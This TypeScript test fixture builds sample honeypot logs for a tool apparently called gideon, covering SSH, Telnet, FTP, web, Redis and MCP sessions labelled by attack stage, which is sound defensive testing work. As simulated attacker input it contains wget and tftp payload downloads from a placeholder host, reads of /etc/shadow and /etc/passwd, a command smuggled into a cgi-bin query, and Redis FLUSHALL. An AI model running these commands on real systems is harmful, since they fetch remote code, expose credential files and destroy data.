// Events as gideon logs them with the rules it ships (commit eb69916): the same messages,
// statuses and empty fields, and `Stage` only where the rule that matched sets one. Logins,
// session ends, captured files and MCP calls never have it, and session starts only when
// a command came with the connection.
import type { GideonEvent } from "@/lib/types"
import type { Stage } from "@/lib/threads/stages"
import { ev, iso, SHA } from "./thread-events"

type Fields = Partial<GideonEvent>

interface ShippedSession {
  name: string
  /** The client's events in order, a few seconds apart. */
  events: Fields[]
  /** What the Sessions view shows for it. */
  stages: Stage[]
  furthest: Stage
  uploads?: number
}

const URL_X = "http://198.51.100.200/x.sh"

/** gideon fills SessionID with ID for these. */
const connection = (id: string, service: Fields, events: Fields[]) => events.map((e) => ({ ID: id, SessionID: id, ...service, ...e }))
/** The last event of an SSH, Telnet or TCP connection says little: no IP, no service. */
const END = { Status: "End", SourceIp: "", SourcePort: "", Description: "" }

const SSH = { Protocol: "SSH", Description: "SSH interactive" }
const ssh = (id: string, events: Fields[]) => connection(id, SSH, [...events, { ...END, Msg: "End SSH Session" }])
const sshStart = { Msg: "New SSH Terminal Session", Status: "Start", User: "root" }
const sshCommand = (Command: string, more: Fields = {}) => ({ Msg: "SSH Terminal Session Interaction", Command, ...more })

const TELNET = { Protocol: "TELNET", Description: "TELNET interactive", User: "root" }
const telnetCommand = (Command: string, more: Fields = {}) => ({ Msg: "TELNET Terminal Session Interaction", Handler: "configured_regex", Command, ...more })

const FTP = { Protocol: "FTP", Description: "FTP backup server", User: "backup" }
const ftpCommand = (Command: string, more: Fields = {}) => ({ Msg: "FTP Session Interaction", Command, ...more })

const tcp = (id: string, Description: string, events: Fields[]) =>
  connection(id, { Protocol: "TCP", Description }, [
    { Msg: "New TCP Session", Status: "Start" }, ...events.map((e) => ({ Msg: "TCP Session Interaction", ...e })), { ...END, Msg: "End TCP Session" },
  ])

let requests = 0
/** Requests have an ID each and share the SessionID of the cookie. */
const web = (SessionID: string, Description: string, events: Fields[]) =>
  events.map((e) => ({ Protocol: "HTTP", Description, SessionID, ID: `request-${++requests}`, Msg: "HTTP New request", Status: "Stateless", HTTPMethod: "GET", UserAgent: "example-agent/1.0", ...e }))

const captured = (Source: string) => ({
  Msg: "Artifact captured", Status: "Stateless", Artifact: { SHA256: SHA, MD5: "b".repeat(32), Size: 120, MimeType: "text/plain; charset=utf-8", Source, Truncated: false, Stored: true },
})

export const SHIPPED: ShippedSession[] = [
  {
    name: "SSH login",
    events: connection("ssh-login", SSH, [{ Msg: "New SSH Login Attempt", Status: "Stateless", User: "root", Password: "example", Client: "SSH-2.0-Go" }]),
    stages: ["connect", "credentials"], furthest: "credentials",
  },
  {
    name: "SSH shell",
    events: ssh("ssh-shell", [sshStart, sshCommand("uname -a", { Stage: "enumeration" }), sshCommand("hostname", { Stage: "enumeration" }), sshCommand("pwd"), sshCommand("chmod +x /tmp/x", { Stage: "command" })]),
    stages: ["connect", "enumerate", "execute"], furthest: "execute",
  },
  {
    name: "SSH shell with only looking around",
    events: ssh("ssh-look", [sshStart, sshCommand("ls"), sshCommand("ps", { Stage: "enumeration" })]),
    stages: ["connect", "enumerate"], furthest: "enumerate",
  },
  {
    // The rules here would say "upload"; the catch-all rule says "command".
    name: "SSH download command, logged as a command",
    events: ssh("ssh-wget", [sshStart, sshCommand(`wget ${URL_X}`, { Stage: "command", ArtifactURLs: [URL_X] })]),
    stages: ["connect", "execute"], furthest: "execute", uploads: 1,
  },
  {
    // The rules here would say "enumerate" and "download".
    name: "SSH secrets read, logged as a command",
    events: ssh("ssh-shadow", [sshStart, sshCommand("id; cat /etc/shadow", { Stage: "command" })]),
    stages: ["connect", "execute"], furthest: "execute",
  },
  {
    // A command sent with the connection: the Start event has the command and its stage.
    name: "SSH raw command with an inline payload",
    events: connection("ssh-raw", SSH, [
      { Msg: "SSH Raw Command", Status: "Start", User: "root", Command: "echo ZXhhbXBsZQ== | base64 -d > /tmp/x", Stage: "command" }, captured("inline_payload"),
    ]),
    stages: ["connect", "execute", "upload"], furthest: "upload", uploads: 1,
  },
  {
    name: "SSH file copy",
    events: connection("ssh-scp", SSH, [{ Msg: "SSH Raw Command", Status: "Start", User: "root", Command: "scp -t /tmp/x", Handler: "scp_upload" }, captured("scp_upload")]),
    stages: ["connect", "execute", "upload"], furthest: "upload", uploads: 1,
  },
  {
    name: "Telnet shell",
    events: connection("telnet-shell", TELNET, [
      { Msg: "New TELNET Terminal Session", Status: "Start" }, telnetCommand("ls -la", { Stage: "enumeration" }), telnetCommand("cat /etc/passwd"), telnetCommand("", { Handler: "not_found" }), telnetCommand("uptime", { Stage: "enumeration" }),
      telnetCommand(`tftp -g -r x.sh 198.51.100.200`, { Stage: "command" }), { ...END, User: "", Msg: "End TELNET Session" },
    ]),
    stages: ["connect", "enumerate", "execute"], furthest: "execute",
  },
  {
    name: "FTP session",
    events: connection("ftp-session", FTP, [
      { Msg: "New FTP Session", Status: "Start", User: "" }, { Msg: "New FTP Login Attempt", Status: "Stateless", Password: "example" }, ftpCommand("LIST /"),
      ftpCommand("PORT 198,51,100,66,31,144", { Handler: "active-mode", Severity: "medium", Stage: "scan", Metadata: { ftp_requested_address: "198.51.100.66:8080" } }),
      ftpCommand("RETR /backups/backup.log", { Handler: "sensitive-download", Severity: "high", Stage: "download", Metadata: { ftp_path: "/backups/backup.log" } }),
      captured("ftp_upload"), ftpCommand("STOR /incoming/x.sh", { Handler: "upload", Severity: "high", Stage: "upload", Metadata: { ftp_path: "/incoming/x.sh" } }),
      ftpCommand("QUIT"), { Msg: "End FTP Session", Status: "End" },
    ]),
    stages: ["connect", "scan", "enumerate", "credentials", "download", "upload"], furthest: "upload", uploads: 1,
  },
  {
    name: "FTP download no rule names",
    events: connection("ftp-readme", FTP, [{ Msg: "New FTP Session", Status: "Start", User: "" }, ftpCommand("RETR /README.txt", { Metadata: { ftp_path: "/README.txt" } })]),
    stages: ["connect", "download"], furthest: "download",
  },
  {
    name: "website",
    events: web("00000000000000a1", "WordPress 6.9.4", [
      { RequestURI: "/" }, { RequestURI: "/wp-json/wp/v2/users", Stage: "enumeration" }, { RequestURI: "/wp-login.php", HTTPMethod: "POST", Body: "log=admin&pwd=example", Stage: "credential" },
    ]),
    stages: ["connect", "enumerate", "credentials"], furthest: "credentials",
  },
  {
    name: "admin login decoy",
    events: web("00000000000000a2", "Web administration console", [
      { RequestURI: "/admin/login", Handler: "admin-login-page", Severity: "low", Stage: "scan" },
      { RequestURI: "/admin/login", HTTPMethod: "POST", Body: "username=admin&password=example", Handler: "admin-login-attempt", Severity: "medium", Stage: "credential" },
    ]),
    stages: ["connect", "scan", "credentials"], furthest: "credentials",
  },
  {
    name: "exposed files decoy",
    events: web("00000000000000a3", "Web server with exposed files", [
      { RequestURI: "/server-status", Handler: "server-status", Severity: "medium", Stage: "enumeration" },
      { RequestURI: "/.env", Handler: "env-file", Severity: "high", Stage: "download", Metadata: { bait_template: "env" } }, { RequestURI: "/nothing", Handler: "not-found" },
    ]),
    stages: ["connect", "enumerate", "download"], furthest: "download",
  },
  {
    // The rules here would say "enumerate" and "execute".
    name: "script probe with a command, logged as a scan",
    events: web("00000000000000a4", "Web server with exposed files", [{ RequestURI: "/cgi-bin/x.cgi?c=wget%20http://198.51.100.200/x.sh", Handler: "cgi-bin-script-probe", Severity: "high", Stage: "scan" }]),
    stages: ["connect", "scan"], furthest: "scan",
  },
  {
    name: "Docker API decoy with a captured body",
    events: web("00000000000000a5", "Docker Engine API 24.0.7", [
      { RequestURI: "/version", Handler: "docker-version", Severity: "low", Stage: "enumeration" },
      { RequestURI: "/v1.43/containers/create", HTTPMethod: "POST", Body: '{"Image":"example"}', Handler: "docker-create-container", Severity: "high", Stage: "command" },
      { ...captured("http_body"), HTTPMethod: "", UserAgent: "" },
    ]),
    stages: ["connect", "enumerate", "execute", "upload"], furthest: "upload", uploads: 1,
  },
  {
    name: "Redis",
    events: tcp("tcp-redis", "Redis 7.2.4", [{ Command: "INFO", Handler: "info", Stage: "enumeration" }, { Command: "FLUSHALL", Handler: "catch_all" }]),
    stages: ["connect", "enumerate", "execute"], furthest: "execute",
  },
  {
    name: "Memcached",
    events: tcp("tcp-memcached", "Memcached 1.6.21", [{ Command: "stats", Handler: "stats", Stage: "enumeration" }]),
    stages: ["connect", "enumerate"], furthest: "enumerate",
  },
  {
    name: "SQL Server handshake, which no rule names",
    events: tcp("tcp-mssql", "Microsoft SQL Server 2019", [{ Command: "\u0012\u0001\u0000/", Handler: "prelogin_response" }]),
    stages: ["connect", "scan"], furthest: "scan",
  },
  {
    // MCP tools can't have a stage, so this rests on the rules here.
    name: "MCP tool",
    events: [{
      Protocol: "MCP", Description: "MCP Honeypot", ID: "mcp-1", SessionID: "mcp-session-0123456789abcdef", Msg: "New MCP tool invocation", Status: "Stateless", Command: "tool:system-log|map[filter:error]",
    }],
    stages: ["connect", "execute"], furthest: "execute",
  },
]

/** An address per session, so that no rule about several of them applies. */
export const ipOf = (i: number) => `192.0.2.${i + 10}`

/** The log file with all of them; like gideon's, without the optional fields that are not set. */
export const shippedLog = (start: number) =>
  SHIPPED.flatMap(({ events }, i) =>
    events.map((e, n) => {
      const event = ev({ SourceIp: ipOf(i), ...e, DateTime: iso(start + i * 600_000 + n * 3000).replace(/\.\d+Z$/, "Z") })
      return JSON.stringify({ event, level: "info", msg: "New Event", status: event.Status, time: event.DateTime }) + "\n"
    }),
  ).join("")
